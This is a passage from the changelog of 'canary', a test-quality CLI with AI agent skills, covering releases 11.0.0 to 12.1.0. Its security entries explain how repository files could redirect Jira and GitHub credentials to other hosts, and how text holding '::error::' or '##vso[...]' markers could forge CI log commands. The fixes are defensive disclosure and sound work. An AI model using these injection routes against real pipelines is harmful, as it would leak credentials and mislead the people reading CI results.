<!-- markdownlint-disable MD024 -->

# Changelog

All notable changes to this project are documented in this file.

The format is based on [Keep a Changelog](https://keepachangelog.com/en/1.1.0/),
and this project adheres to
[Semantic Versioning](https://semver.org/spec/v2.0.0.html).

This changelog starts at **v4.0.0**. Earlier releases (v1.0.0–v3.0.0, published
under the project's former name) are documented in the
[GitHub Releases](https://github.com/bop-clocktower/canary/releases) history.

## [Unreleased]

### Added

- **The report pages on the canary site count visits too.** The deploy adds
  Vercel Web Analytics to them, as the product site already had. Barda's own
  output is unchanged, and the review page is left out.
- **Links to the canary site show a picture when shared.** The home page also
  has a link that skips the menu, and the site has a `robots.txt`.
- **The PR Guardian guide starts with a workflow to copy.** It runs the
  published package, so it works outside this repo.

### Fixed

- **The CI examples for `canary check` and `canary verify` run Canary.** They
  used `npx canary`, which is a different package on npm. They now use
  `canary-test-cli`.
- **The docs match 12.1.0.** Notes about commands that have since shipped are
  gone, and the `check` guide says which part is not released yet. Getting
  Started shows the install commands, and Troubleshooting no longer asks for
  Python files.
- **The command `check` prints to record a removed test now runs in CI.** It
  passes `--allow-executable-skills`, which `canary skills run` needs when there
  is no terminal. Before, pasting it into CI or an agent's shell was refused.
  The same goes for katana's own `--check --record` command.

- **`review-test` and `flake-check` skip `fixtures/` folders.** Planted defects
  in test data were reported as real. Folders named `fixtures` or `__fixtures__`
  under the path you pass are left out and counted on stderr. If nothing else is
  left, the run abstains. Name the folder or file to lint it (#2096).
- **SOUND-002 fires only on computed values.** It now needs an arithmetic
  operator in the actual, so `expect(facts.rank).toBe(0.9)` is quiet. The catch:
  `expect(add(0.1, 0.2)).toBe(0.3)` and values computed on an earlier line are
  no longer reported (#2096).
- **`blackhawk` allows a baseline captured only for comparison.**
  `const before = Date.now()` used only as one end of a bracket around a later
  result is no longer BH001. A one-sided bound still reports (#2096).
- **`vacuity-check` no longer flags tests about tracked files.** A test that
  reads a repository file or `git ls-files` and writes nothing was judged
  against whatever the rest of the file imports. VAC-002 and VAC-003 now skip it
  and say so; add `// @covers <symbol>` to have it checked (#1231).
- **`canary check --base` fails only on findings the PR added.** Before, every
  finding in a changed file counted as new, so a one-line edit to an old test
  file failed on findings that were already there. Now it scans the base copy of
  each changed file and counts a finding it had as older, unless the PR added a
  line that holds it. `removed-tests` still counts every skip in a changed file.
- **The CI examples for six skills work.** `blackhawk`, `fail-fast`,
  `instrument`, `katana`, `screech` and `signal` were missing
  `--allow-executable-skills`, so in CI they exited 3 without running. The
  katana example now writes the critical-areas map first, because katana can't
  alarm without it, and the critical-areas guide says katana reads
  `.canary/critical-areas.json` by default.

## [12.1.0] - 2026-12-31

A minor release about proving the tests that matter. `canary check` fails a PR
only on new test problems, `canary verify` proves the critical journeys a PR
touches, and `canary audit` shows where CI time goes. Canary also has a product
site. Nothing breaks.

### Changed

- **`setup-harness` sets up five CI workflows, not six.** It no longer asks for
  `harness-architecture.yml`. `harness-security.yml` runs the same two commands,
  `check-deps` and `validate`. If you have both, you can delete the first one.
  If its check is required in your branch rules, remove it there before you
  merge the deletion, or no PR can merge.
- **The QA site opens with the answer.** Each page starts with one line saying
  whether the tests passed, in yellow, red or gray, then what needs attention
  and one row per suite with its recent runs. Eleven panels became eight. The
  elements `canary-summary`, `canary-pipeline-health`, `canary-pass-rate`,
  `canary-failures-by-area`, `canary-flaky` and `canary-register` are gone: use
  `canary-verdict`, `canary-suites` and `canary-flaky-skipped`. The feed format
  is unchanged.

### Added

- **Our own CI timings go to Honeycomb.** `ci-traces.yml` sends each finished
  run of the four main checks as a trace: the run, its jobs and their steps,
  with names, timings, results, branch and SHA. Commit messages, names and
  emails are not sent. This is for this repo only; nothing in the published
  package sends data.
- **`canary trace-outline <trace.zip>` shows a trace's page structure without
  its text.** It prints the last DOM in a Playwright trace with text, labels,
  values and URLs masked. Text shows only when it is a literal in a file passed
  with `--known`. A trace with no DOM snapshot exits 3. Numbers in ids and test
  ids are masked, but a name spelled out in one (`row-jane-doe`) is not.
- **`canary audit <folder>` shows where CI time goes and which tests ran more
  than once.** It reads downloaded JUnit or `canary.run/1` results and GitHub's
  job lists, and reports wait time, machine time, tests that several jobs ran,
  and test time by "ran against" label. `--compare` sets two groups of CI runs
  side by side, with no verdict on fewer than five. It exits 3 if it read no
  test results. See [the guide](docs/guides/audit.md).
- **`canary check` fails a PR only on new test problems.** With `--base <ref>`
  it scans the whole path, fails on findings in files the change touched, and
  gives older ones as one count. It runs four checks. Three take the baseline
  files you already have: `vacuity`, the same scan as `canary vacuity-check`,
  `isolation`, the static scan of `canary-savant`, and `time-dep`, the same scan
  as `canary-blackhawk`. The fourth, `removed-tests`, finds tests that were
  deleted or skipped with no row in `.canary/quarantine.json`, and any left on
  `.only`. A renamed test counts as deleted. Deleted tests need `--base`. It
  exits 3 if a check read no tests or didn't finish. `vacuity-check` still
  works, and now names `canary check` on stderr. With `--base` it also sees a
  submodule that moved when the repo tells git to ignore submodules. See
  [the guide](docs/guides/check.md).
- **`canary verify` proves the critical journeys a PR touches.** Mark a journey
  `"critical": true` in `.canary/coverage.json` and add a `verify` block that
  says how its tests run. With `--base <ref>` it runs the tests of the journeys
  the change touches, once, with a time limit. A journey is proved when a test
  passed live and none failed. Mocked, skipped, missing and old results prove
  nothing. It exits 1 if a journey isn't proved, and 3 if nothing could be
  checked. The journeys and their rules come from the base, so a PR can't lower
  its own bar. `--list` shows what would run and starts nothing. See
  [the guide](docs/guides/verify.md).
- **`canary check` runs on canary's own PRs.** `canary-check.yml` checks the
  tests a PR changed. It's advisory for now.
- **`canary verify` runs on canary's own site.** Three journeys open the home
  page, a guide and the demo report in a real browser. They run on PRs that
  change the site, and on the public site after each deploy.
- **Canary has a product site.** `meet-canary.vercel.app` has a home page,
  Features, Guides, Docs and Examples, with search. The guides and docs come
  from the Markdown in this repo. The QA reports move to `/reports/` there, and
  the old `canary-reports.vercel.app` address redirects to them. The site counts
  visits with Vercel Web Analytics; the reports don't.
- **`canary-barda --sites` can leave a site off its front page.** An entry with
  `"unlisted": true` is built at its address, with no link to it and a request
  that search engines skip it. It is still public.
- **`canary-barda --home URL` links the logo on every page to your site's home
  page.** Without it the logo stays plain text.
- **`canary-katana --json` says more.** Each row in `captured` has `ledgered`,
  which says if the ledger already recorded it, and `--check --json` lists the
  git checkouts it didn't scan in `nested_repos`.

### Fixed

- **A skill installed on its own now runs.** `npx skills add` copies one skill
  folder without the code the skills share, so all 23 executable skills crashed
  on their first import. They now notice and run the published CLI's copy, which
  `npx` downloads the first time. If it can't, they exit 3. Skills that call
  `canary` also say how to run it without installing it (#2194).
- **`claude plugin validate` passes with no warnings.** The plugin has an icon,
  and files that were not part of it moved: the skills guide is now
  `docs/guides/agent-skills.md` (#2194).
- **Tests that import their target through a `tsconfig` path alias are checked
  in full.** `canary check`, `canary vacuity-check` and `canary-cassandra` read
  only relative imports, so `@/cart` left a test partly checked, or judged it on
  its fixture import alone. `canary inventory` dropped those imports too, so
  `ci-ready` called covered code untested. Both now follow `paths` and `baseUrl`
  in the nearest `tsconfig.json` or `jsconfig.json`. A suite that uses aliases
  can show new findings, because more of it is checked (#2134, #1915).
- **`canary-katana --check` no longer scans what git ignores, or another git
  checkout inside the repo.** A path inside an ignored folder now matches
  nothing and exits 3. It used to be scanned.

- **`canary-savant` and `canary-blackhawk` no longer count a test file they
  can't read as scanned.** They used to report such a file as clean. It is now
  named in the report and in `summary.unreadable_files`, and `--strict` exits 3
  if nothing could be read.
- **`canary vacuity-check` checks what a `@covers` tag says (#1982, #1986).** A
  test that reaches the named code through a helper in the same file is no
  longer reported. `// @covers list.GET` now checks `GET`, not just `list`, and
  every `@covers` line above a test is checked, not only the last. This can
  report a tag that was wrong all along.
- **`canary ci-ready` no longer passes `critical-paths` on an old risk list.** A
  list more than 30 days old, or with no readable `generated` date, now gives
  `warn` with the reason, so the verdict is `incomplete` instead of `ready`. The
  `incomplete` line also counts warnings; it used to say "0 check(s) skipped"
  when a warning was the only cause.
- **`FLAKE-002` no longer flags a timer a unit test awaits.** A line such as
  `await new Promise((r) => setTimeout(r, 5))` is reported only in files that
  drive a browser. A timer nothing awaits is still critical, and in a unit test
  the advice no longer names a Playwright call.
- **`canary vacuity-check` no longer says tests passed.** It reads tests and
  never runs them, so a clean scan now says `No findings in N test(s)`. If it
  skipped a check on some, it adds `, but not every check ran`.
- **Runs recorded in mixed time zones are ordered by when they happened
  (#2139).** `canary order`, its time-to-first-failure report, manhunter's
  latest run, and `--since` on `analyze spikes` and `analyze common-failures`
  compared timestamps as text, so `23:00-06:00` counted as older than `01:00Z`
  the next day. A run with no readable time now counts as the oldest. `--since`
  exits 2 on a value that is not an ISO 8601 date or time.
- **The test healer and generator are told not to turn a product bug into a
  green test.** `canary-test-healer` and `canary-test-generator` now stop with
  `SUSPECTED_SUT_BUG` when the product returns something the test did not
  expect, and change an expected value only with a cited source.
- **The test healer no longer reads raw page HTML from a trace.** It unzipped
  the served HTML into the session, which could include member data, and that
  HTML was the page as first served, not as it failed. It now uses
  `canary trace-outline`.
- **MCP test counts (#1939).** `canary__run_tests` reports the number of
  executed tests and flags skipped-only runs with `abstained` and a reason. If
  the tool cannot read a summary, `passed` and `failed` can both be `null`.
  Check `runner_error` for runner failures, which previously set `failed` to 1.
  The response still includes the exit code and output.
- **Text from a repository can no longer act as a CI command in canary's output
  (#2079, #2129).** A file name, test title or argument holding `::error::`,
  `##[error]` or `##vso[...]` is now escaped in what `canary` and every skill
  CLI print, `--json` included, and in the report files they write. The JSON
  parses to the same values. Stored data is not escaped (the history store,
  ledgers and saved run records), so do not print it in a CI log. This covers
  the test output `canary run` prints, so annotations your test runner writes
  for GitHub no longer show up there. Run the test runner directly if you need
  them.
- **`canary-katana` gives the line of the test that went.** When two
  parameterised tests share a title and one is deleted or skipped, it could
  report the line of the other one.
- **History is read in time order when a store mixes time zones (#2084).**
  Timestamps were sorted as text, so the flaky, timeline, summary, spike and
  area reports could use the wrong runs, and `canary history trim` could drop a
  newer run and keep an older one. A crash during a trim no longer leaves half a
  store. A run whose timestamp cannot be read is now always kept, with a
  warning, and `--json` counts it as `undated`. Trimming needs write access to
  the store's folder, not only the file.
- **`canary history push` and `history migrate` handle files they cannot read
  (#2084).** A missing file now exits 2. `push` refuses a file with a corrupt
  line, and `migrate` counts corrupt lines as skipped.
- **`canary analyze` refuses a count that is not a whole number of at least 1
  (#2084).** A typo in `--weeks`, `--min-suites`, `--min-green` or
  `--recent-failures` printed a clean report at exit 0. It now exits 2.
- **`canary migrate` and the skill freshness check stop on a deploy manifest
  they cannot use (#2084).** A damaged `.deploy-manifest.json` was read as
  empty, so outdated skills looked like local edits. A damaged one, or a link to
  a missing file, now exits 2 before anything is written. `--apply` still
  refuses a working link with exit 1, now before it copies any skill.
- **`canary-unquarantine` matches pytest class methods and parametrized cases
  (#2084).** They never matched their ledger row before. When it cannot be sure
  a result belongs to a test, it says why and leaves the test quarantined.
- **`canary-fail-fast` and `canary-test-reporter` agree on a test whose status
  is unknown (#2074).** Both now count it as not run, unless an attempt failed.
  A run of only unknown tests is reported as abstained instead of passed.
- **A gate abstains when its check count is not a whole number (#2097).**
  `Infinity` or `0.5` used to read as a clean pass.
- **Jira calls time out, and refuse redirects (#2110).** A host that never
  answered stalled the run, and a comment redirected to a login page was
  reported as posted. `canary workflow discover --project` also refuses a
  malformed Jira key or GitHub `owner/repo`.
- **The permission matrix refuses control and format characters in endpoint,
  role and tenant names (#2069).** They cannot be seen, and could make the
  generated tests read differently from what runs. It exits 2 and names the
  character.
- **`canary heal-test --pattern` reads regexes after an `if` correctly, and
  heals more page waits (#2127).** It could remove a wait that is the body of an
  `if` when a regex holding a quote or backtick stood above it. It now also
  handles `this.page.waitForTimeout(...)` and `page?.waitForTimeout(...)`, and
  lists waits on any other object's `page`.
- **Tests below a regex that holds quotes and follows a comment are no longer
  missed** by `review-test` and the vacuity check (#2127).
- **`canary review-test` no longer takes a number in a backtick string for a
  timing value (#2128).** An issue number in a test title was reported as
  LINT-005. Code inside `${...}` is still checked.
- **`review-test` no longer reads a regex as a ratio (#2096).**
  `text.match(/word/g).length` was reported as a ratio pinned to an integer
  (SOUND-003).
- **`canary-savant` allows a test title that only talks about a run (#2096).** A
  JavaScript or TypeScript title such as "suffixes a sharded run before the
  extension" was reported as depending on order (SV004).
- **Very long lines with many unclosed regex brackets no longer slow canary down
  sharply (#2117).** This affected `review-test`, `flake-check`, `vacuity-check`
  and `heal-test`.
- **Skipped tables are read as skipped (#1703).** Tests under `xit.each`,
  `xtest.each`, `describe.skip.each` or `xdescribe.each` were read as part of
  the test above, or checked as if they ran.
- **Conditional and concurrent tests are counted (#1703).**
  `it.concurrent(...)`, `it.skipIf(...)(...)` and `it.runIf(...)(...)` are now
  tests of their own. You may see a higher test count and a few new findings.
- **`flake-check` and `review-test` flag more spellings of a hardcoded page wait
  (#1703):** `page?.waitForTimeout(...)`, `page!.waitForTimeout(...)` and spaces
  around the dot. A call split over two lines is still missed.
- **The PR guardian reports a changed line in a callback that never ran
  (#2130),** even when the call around it did. The same goes for the later lines
  of a short arrow function (`const f = (x) => ...`) that nothing calls. Both
  read as covered before, so you may see new findings on code that was never
  tested.
- **The PR guardian no longer asks for tests for `.d.mts` and `.d.cts` files
  (#2130).** They hold only type declarations, like `.d.ts`. If you set your own
  `heuristicExclude` list, add `**/*.d.mts` and `**/*.d.cts` to it.
- **`canary-katana` sees parameterised tests, and titles on their own line
  (#2126).** Deleting or skipping an `it.each(...)('title')` or `test.for` test,
  or one whose title is on the next line, was not recorded and raised no alarm.
  A deleted `it.skipIf(...)('title')` is now recorded too. Reformatting a title,
  editing a table or renaming a parameter records nothing.
- **`canary-katana --check` reads the same forms (#2126).** A repo that already
  has skipped `.each` tests, or skips such as `it.concurrent.skip`, sees them
  reported as unledgered once, and a committed `it.only.each` fails. Run
  `--check --record` to add rows for the skips. `canary-unquarantine` finds
  these tests but does not lift a parameterised one by itself.
- **`canary-katana` records a test that is lost when two branches merge
  (#2133).** One branch skips or edits the test, and the other renames its file
  and drops it. Read from `git log -p --format=`, that was recorded only as
  skipped, or not at all.

### Security

- **The product site's dependencies are patched.** Astro, `css-what` and
  `domutils` move past the advisories published on 2026-12-31. They are used to
  build the site only; the published npm package never included them. This repo
  now builds and tests on Node 22.24.0, which the new Astro needs.

## [12.0.0] - 2026-12-28

A major release about what a green result proves. Results can now say what they
ran against, and canary has its own config file, so it needs no harness. It also
closes more checks that passed, or said nothing, when they should not have.

Four changes are breaking: three in `canary ticket-update` and
`canary critical-areas` output or exit codes, and where
`canary guardian pr-check --emit-analysis` puts its findings. Each entry below
says how to migrate.

### Breaking changes

- **`canary ticket-update` with no linked ticket exits 3, not 0 (#1552).** The
  run had nothing to post to or move, so 0 read as success. It now abstains,
  live and with `--dry-run`. To migrate, link the run to a ticket, or treat exit
  3 as "nothing to do" in the calling script.
- **`canary critical-areas` no longer writes `rank_score` (#1557).** It was a
  second name for `risk_score`. Read `risk_score` instead. `canary briefing`
  reads it too, and falls back to `rank_score` for an older file.
- **`canary ticket-update` skips the Jira step for a GitHub ticket (#1552).** A
  passing run on `#12` posted its comment and then exited 1, because `#12` is
  not a Jira key. It now posts the comment and exits 0. With `--transition-only`
  there is nothing to do, so it exits 3.
- **`canary guardian pr-check --emit-analysis` saves findings without harness.**
  With no `.harness/` folder it used to post the sticky comment instead. It now
  writes to `.canary/analyses/` and posts nothing. To migrate, add
  `--post-comment` if you relied on that comment. A harness repo, one with
  `.harness/` or `harness.config.json`, sees no change.

### Deprecated

- **`/canary:canary-<x>` slash commands stay through 12.x (#1773).** The 11.0.0
  notes said they would go in 12.0.0. The CLI has to accept bare names first,
  and that has not shipped. They are now removed in v13.0.0, and the CLI's
  `canary-<x>` names in v14.0.0. Use `/canary:<x>`.

### Added

- **Results can say what they ran against.** Label a run `live`, `fake-backend`
  or `mocked` with `canary history record --ran-against`, the reporter's
  `ranAgainst` option or a `ran-against` annotation.
  `canary coverage-map report` then shows how many journeys passed live, and
  disputes a `live` label when the test file has a mock in it.
- **The QA site shows what each run ran against.** Pipeline health and Pass rate
  print the label beside the result, and `unknown` when a run has none.
  `canary-starling` now carries the labels from the run history into the feed.
- **`canary.config.json`, so canary needs no harness file.** Put your settings
  in a top-level `guardian` block at the root of the repo. When it is absent,
  `harness.config.json` is still read as before.
- **`manhunter`, `adoption` and `canary-batgirl` find guardian records on their
  own.** They read `.canary/analyses/`, or `.harness/analyses/` in a harness
  repo, which is the rule the guardian writes by.

### Changed

- **Parameterised tests are counted (#1703).** `vacuity-check`, `review-test`
  and `inventory` left out `it.each`, `test.each`, `it.for` and tagged-template
  tables, and reported their findings on the test above. Expect higher test
  counts, and possibly new findings.
- **`canary-katana` points out a removed test that may only have been renamed
  (#1528).** When one new test in the same file has the same body, the output
  names it and asks you to check it. The test is still recorded as removed, and
  alarms and exit codes are unchanged. `--json` gains an optional
  `possible_rename` on the `captured` entry.
- **`canary ci-ready` no longer fails on a single flake (#1523).** The flakiness
  check fails only when one test is at or over 10% and went wrong at least twice
  in the window. Anything less warns. The output names the test and how many
  times it went wrong.
- **Directory scans follow `.gitignore` and leave out nested checkouts
  (#1362).** `vacuity-check`, `review-test`, `flake-check`, `inventory`,
  `canary-savant` and `canary-blackhawk` read every copy of a suite kept in a
  gitignored worktree, about 27x too many files in one repo. They now leave out
  what git ignores, and any directory below the root with its own `.git`, git
  submodules included. `vacuity-check`, savant and blackhawk list the nested
  checkouts git does not ignore as `skipped_nested_repos` in `--json`. A path
  you name yourself is always read. If a baseline was recorded from a checkout
  with nested worktrees, record it again.
- **`VAC-003` skips an absence-only test when a sibling proves the target runs
  (#1363).** If another test in the same `describe` asserts a positive result of
  the same target, the test is a guard. It becomes a `skipped` entry marked
  `"sibling_positive": true`, so fewer tests are reported and the rest can still
  be audited. JS/TS only.
- **The `canary.site/1` validator warns about records that disagree (#1151).**
  It warns when a run's scope is missing from `scopes`, when a suite's latest
  run has no results, and when `flaky_runs` is more than `window_runs`. The exit
  code stays 0. `--json` gains `warnings`, and `canary-starling` prints them.

### Fixed

- **`canary ticket-update --dry-run` no longer promises a GitHub comment that
  the live run cannot post (#1552).** Without a usable `owner/repo`, both exit 1
  and say how to name the repository.
- **`review-test` and `flake-check` no longer go blind after a quoted backtick
  or triple quote (#1313).** A delimiter inside a string or comment, such as
  `'```'`, was read as opening a multi-line string, so real sleeps and magic
  timings below it were reported as "No issues found". An unterminated `'` or
  `"` now ends at its own line instead of hiding the code after it.
- **`history record` stores a vitest run where every file fails to load
  (#1551).** It abstained with "verified zero items", so the worst run was the
  one the history never held.
- **`ticket-update` says what the live run would do (#1552).** A dry run with an
  unrecognised ticket key now exits 1 instead of promising a comment. A failed
  request for Jira's transitions is reported as that, not as "not reachable".
  With no test file, the advice no longer suggests a branch name that is never
  read.
- **`canary-unquarantine` refuses a manifest file name that only matches as a
  glob (#1549).** `git show` accepted it with no output, and an empty file was
  committed.
- **The security ledger's supply-chain line says it covers npm only (#1555).**
- **`vacuity-check` no longer crashes on a tree of more than about 100,000 files
  (#1362).**
- **Fewer false alarms from `vacuity-check` and `canary-cassandra`.** `VAC-003`
  reads a throwing Testing Library query and a negated absence such as
  `.not.toBeNull()` as presence (#1364). `VAC-002` follows a target registered
  in a setup hook (#1388) and abstains on a type-level test of an inline type
  import (#1366). A test call written in a block comment is no longer counted as
  a test (#1367).
- **Fewer false alarms from `canary-savant`.** `SV001` ignores a declaration
  inside a template literal (#1389), and `SV004` ignores a comment that narrates
  one test's own steps (#1390).
- **`canary-katana` no longer passes when the last real test of a critical area
  goes (#1333).** A test that mocks the area (`vi.mock` or `jest.mock`, directly
  or through its barrel) does not count as its coverage. A deleted test is
  judged by its file as it was before the diff, at its old path if the diff
  renamed it. A line inside a hunk is no longer mistaken for a file header. When
  a test file's hunks do not match their line counts, `--strict` exits 3 and
  `--json` lists it in `malformed_files`.
- **`canary-katana` notices a test file renamed to a name that is no longer a
  test (#2120).** After `flow.test.ts` becomes `flow.ts`, its tests stop
  running. Each one katana finds in the old file is recorded as removed and can
  raise the last-coverage alarm, as if the file had been deleted. If the old
  file cannot be read, katana says so and works from what the diff shows. With a
  critical-areas map and no alarm, `--strict` then exits 3 instead of 0. A test
  an older version recorded under the new path gains one row under the old path
  on a rerun.
- **`canary-katana --diff-file` reads a series of patches in order (#2120).**
  With `git format-patch` or `git log -p` output, a test edited in one patch and
  removed in a later one was missed. A test that is added back later is still
  not reported.
- **`canary-katana` reads file names with non-ASCII letters or a space at the
  end (#2120).** Deleting `test_ö.py` recorded nothing, and a test in
  `ö.test.ts` was recorded under a garbled path that could not raise its alarm.
  A ledger row already saved that way stays. Running katana again on the same
  change adds a row under the real path, and you can delete the old one.
- **The PR guardian reads each language by its own comment rules (#2119).** A
  `/*` or `//` in a Python comment or string hid the changed lines below it. An
  untested first statement in a Python function no longer counts as covered
  because its `def` line ran. In every language, a statement that starts after a
  `;` on the same line is followed to its end. In a language the guardian cannot
  read, such as Ruby or shell, every changed line that is not blank now counts,
  comments included.
- **The PR guardian no longer hides changed lines behind a misread comment
  (#1553, #1565).** A `/*` inside a multi-line template, or inside a regex after
  `)`, blanked the lines below it. Where the source can be read two ways, a line
  now counts if either reading keeps it. A multi-line template could also get a
  module with runtime code treated as type-only. A long run of empty statements
  no longer makes that check quadratic.
- **`canary heal-test --pattern` no longer breaks the file it heals (#2121).**
  It could cut a call in half, empty a Python block, or make the next line
  depend on an `if`. It now replaces a sleep or wait only when that is a whole
  statement, and keeps a `pass` in a Python block that held nothing else. `.vue`
  and `.svelte` files are read as JavaScript, and `.pyw` files as Python.
- **`heal-test` lists the sleeps and waits it leaves in place (#1743, #2121).**
  It skipped a call that spans lines, or takes a nested call, and printed "No
  auto-fixable patterns found". It now gives the file, line and reason for each
  `time.sleep(...)` and `page.waitForTimeout(...)` it does not replace,
  including one that looks like it is inside a comment or string.
- **`vacuity-check` no longer reads a file name handed to a parser as a script
  handle (#1231).** `parse('x.sh', text)`, or a file name that is only compared,
  made every other test in the file look vacuous. It also follows a
  `describe.each(ROWS)` table passed by name. An `.each` parameter now counts
  only inside its own callback, which can surface vacuous tests that were hidden
  before.
- **`canary critical-areas` says what it lost and why it stopped (#1575).** It
  names an existing map it could not read, whose declared symbols are dropped,
  and says what is wrong with `--root`: missing, a file, a bare repository, or
  inside `.git`. A failed write no longer gives "undefined" as its cause.
- **`canary critical-areas` never fetches from a partial clone (#1575).** Churn
  that needs missing history reads `null`, with a reason.
- **The security ledger reads "not measured" for impossible counts and for a
  tracked `bun.lockb` or `deno.lock` (#1567).** Its freshness check names a
  leftover local audit file.
- **Text quoted from a feed can no longer forge a CI command or a terminal
  escape (#1151).** This covers the contract validator's text output and
  `canary-starling`'s stderr.
- **`canary-katana` escapes the file names it prints (#2120).** A crafted file
  name could be read as a command by the CI log. `--json` output is not covered
  yet (#2129).

### Security

- **A test file can no longer choose the GitHub server that
  `canary ticket-update` posts to (#1552).** With
  `# canary:project: some.host/owner/repo` in the file, `gh` sent the comment to
  that host, along with `GH_ENTERPRISE_TOKEN` if it was set. Only `owner/repo`
  is accepted now, from `--project` too. For GitHub Enterprise, set `GH_HOST`.

## [11.0.0] - 2026-12-23

A major release, mostly security. Canary reads repos it doesn't control, and
several commands trusted what they found there: a committed file could choose
where Jira credentials went, a symlink could aim a write or a delete outside the
repo, and repository text could forge lines in reports. It also closes more
gates that passed after checking nothing, and adds `canary coverage-map report`.

Four changes are breaking: Jira credentials and `ATLASSIAN_URL`, undeclared
skill overrides, undeclared persona overrides, and skill folder paths. Each
entry below says how to migrate.

### Breaking changes

- **Jira credentials go only to the `ATLASSIAN_URL` origin, over https.**
  `.canary/workflow-<KEY>.json` is committed to the repo, and its
  `atlassian_url` used to win over `ATLASSIAN_URL`. So a pull request could
  point `canary ticket-update` at any host, plain http included, and CI would
  send it `ATLASSIAN_USER:ATLASSIAN_TOKEN` as Basic auth. The file's
  `atlassian_url` no longer overrides anything. Requests always go to
  `ATLASSIAN_URL`, which must be https, and credentials are refused, with a
  message naming both origins, in four cases: the stored URL names a different
  scheme, host or port; `ATLASSIAN_URL` is http; the file has a URL but
  `ATLASSIAN_URL` is unset; or `ATLASSIAN_URL` is not a URL. A refused comment
  or transition exits 1, not the exit-3 abstention used for missing credentials,
  and a dry run reports it too. Several projects on different Jira instances in
  one run are no longer supported: run them with separate `ATLASSIAN_URL`
  values. `canary workflow init --atlassian-url` and `canary workflow discover`
  refuse an http URL, and `init` refuses a URL on a different origin from
  `ATLASSIAN_URL`. To migrate, set `ATLASSIAN_URL` to the `https://` origin your
  mapping files name, or remove `atlassian_url` from them.

- **A layered skill that replaces a bundled skill must declare it (#1972, ADR
  0055).** An overlay, `~/.canary/skills/` or `.canary/skills/` skill whose
  `name:` is a bundled skill's name used to replace it silently, so a stub could
  turn a `cli:` gate like `canary-blackhawk --strict` green. `skills run` now
  refuses an undeclared one with exit 2, `overlay lint` reports it as an error,
  and `migrate --apply` does not deploy it (`--check` reports it as `refused`,
  exit 1). A declared override runs and prints a one-line notice to stderr;
  `skills list` marks it and `doctor` lists it in a new `engine:core-overrides`
  row. To migrate, add `overrides: <name>` to the skill's frontmatter.
- **An overlay persona that replaces a core persona or the fallback must declare
  it (#1976).** An overlay's `.canary/personas.json` used to replace a core
  persona (matching its id case-insensitively) and the fallback with no notice.
  Now an undeclared replacement keeps the core definition and adds a warning
  naming the overlay and the id. New ids are still added freely. Every
  resolution reports `origin` and `fallbackOrigin` (`"core"` or
  `"overlay:<name>"`) and `warnings`, and its `reason` names the overlay that
  supplied the persona or set the fallback. These are additive fields in the
  `analyze_file` MCP `persona` block. To migrate, add `"overrides": true` to the
  persona entry, or `"overridesFallback": true` at the top of the file.
- **Plugin slash commands drop the doubled prefix: `/canary:ivy`, not
  `/canary:canary-ivy` (#1773).** The 43 skill folders under
  `agents/skills/claude-code/` now carry bare names (`ivy/`, `shiva/`, …), and
  each `SKILL.md` keeps `name: canary-<x>`, so the old form still resolves as an
  alias. `canary skills run canary-ivy` is unchanged. If a script or config
  points at a skill's files by path, update `claude-code/canary-<x>/` to
  `claude-code/<x>/`.

### Deprecated

- **`/canary:canary-<x>` slash commands (#1773).** They keep working through
  11.x. The CLI learns bare names in the next minor, and the old slash form is
  removed in v12.0.0. The schedule is in
  `docs/changes/1773-drop-canary-prefix/proposal.md`.

### Added

- **`canary doctor` reports undeclared overlay persona overrides (#2033).** A
  new `engine:persona-overrides` row warns for each overlay `personas.json`
  entry that replaces a core persona without `"overrides": true`, and each
  fallback change without `"overridesFallback": true`, naming the overlay and
  the id. It is a warning because the engine keeps core and carries on. A file
  that is not a JSON object is skipped as `cannot verify`; no persona files
  passes with the count. A parity test holds the npm reading to the engine's
  rule in `ts/src/core/persona-overlay.ts`.
- **Leak scan before every commit.** `.githooks/pre-commit` now runs the leak
  gate's own script (`scripts/check_removed_symbols.mjs`) over exactly what the
  commit stages, and blocks the commit on a company identifier or a
  removed-symbol reference. CI's leak gate catches the same thing, but only
  after a push, and a public PR keeps every commit it carried. With no denylist
  the hook says `DEGRADED`, never clean.
- **`canary coverage-map report` maps journeys to depths and lists every
  deployable in the tree (#1857, wildcat phase 1).** Deployables are found from
  framework markers anywhere in the checkout, never from workspace config, so an
  app outside the workspace shows as `unmapped` instead of not at all. Journeys
  come from suite `features`, `.canary/coverage.json` and templates it
  `extends`; each test file is placed on a journey and a depth or listed as
  `unplaced` with the reason. The report prints every denominator and exits 3
  when the root does not exist or it finds no journeys and no deployables to map
  (an exempt `package`, such as a lone root `package.json`, or an ignored
  deployable does not count). A file whose suite names a level no alias maps is
  placed at its known levels and listed under `Unrecognised levels`; `ignore`
  also covers unclassified directories; a template's `match.paths` globs are
  checked at load; an OpenAPI `$ref` path item is reported as a finder failure,
  not read as zero methods.
- **`canary coverage-map report` grades each cell from test results (#1857,
  wildcat phase 2, ADR 0056).** Results come from `--runs`, `--results` (Vitest
  and Playwright JSON, JUnit XML) and the local history store. A cell reads
  `covered`, `stale`, `skipped`, `waived`, `na`, `gap`, `unknown` or `excluded`;
  a failure is a marker on a covered cell. The static level reads `wired` when a
  GitHub Actions job runs the tests. The report leads with "N of M journeys
  covered at every depth", abstains instead of printing 0 of 0, and exits 3 when
  the named result files held no results and no other source held any. A report
  with no timestamp is never fresh, and no source is named by an absolute path.
  Manifest `waivers` and `window` are read and checked. `--json` now prints
  `canary.coverage/1`, which replaces `canary.coverage-preview/0`.
- **One shared hardening module for skill output (#1906, ADR 0051).**
  `agents/skills/lib/hardening/` now owns how a skill makes untrusted text safe:
  `plain`, `md`, `visible`, the `within` containment predicate with
  `symlinkOnPath`, and content-free parse and read errors. canary-batgirl,
  canary-ivy, canary-dev-pipeline, canary-hawk-dove and canary-harley use it,
  and their own escaper copies are gone. A hostile-input corpus
  (`agents/skills/test/fixtures/hardening-corpus.json`: 18 control and invisible
  classes and 6 Markdown classes) runs against the module and against the
  `ts/src` helpers. On the `ts/src` side, each class a helper still lets through
  is an expected failure that names the issue that fixes it (#1956, #1993).

### Changed

- **`canary skills verify` runs documented examples with the canary that is
  running.** It used to spawn `<root>/ts/bin/canary.js` from the tree it
  inspects. To run them with another CLI, pass `--canary-bin <path>`. Canary's
  own dogfood run already uses `node ts/bin/canary.js`, so nothing changes
  there.
- **Harness telemetry is off in this repo.** `harness.config.json` now commits
  `telemetry.enabled: false`. The vendored `telemetry-reporter.js` Stop hook
  sent skill events to PostHog with `git config user.name` as the `distinct_id`
  whenever `.harness/telemetry.json` set no alias, so every contributor who
  opened this public repo in Claude Code sent their name by default. Nothing in
  canary reads that data. `ts/test/harness-telemetry-off.test.ts` runs the real
  hook against the committed config, with a positive control, so the off switch
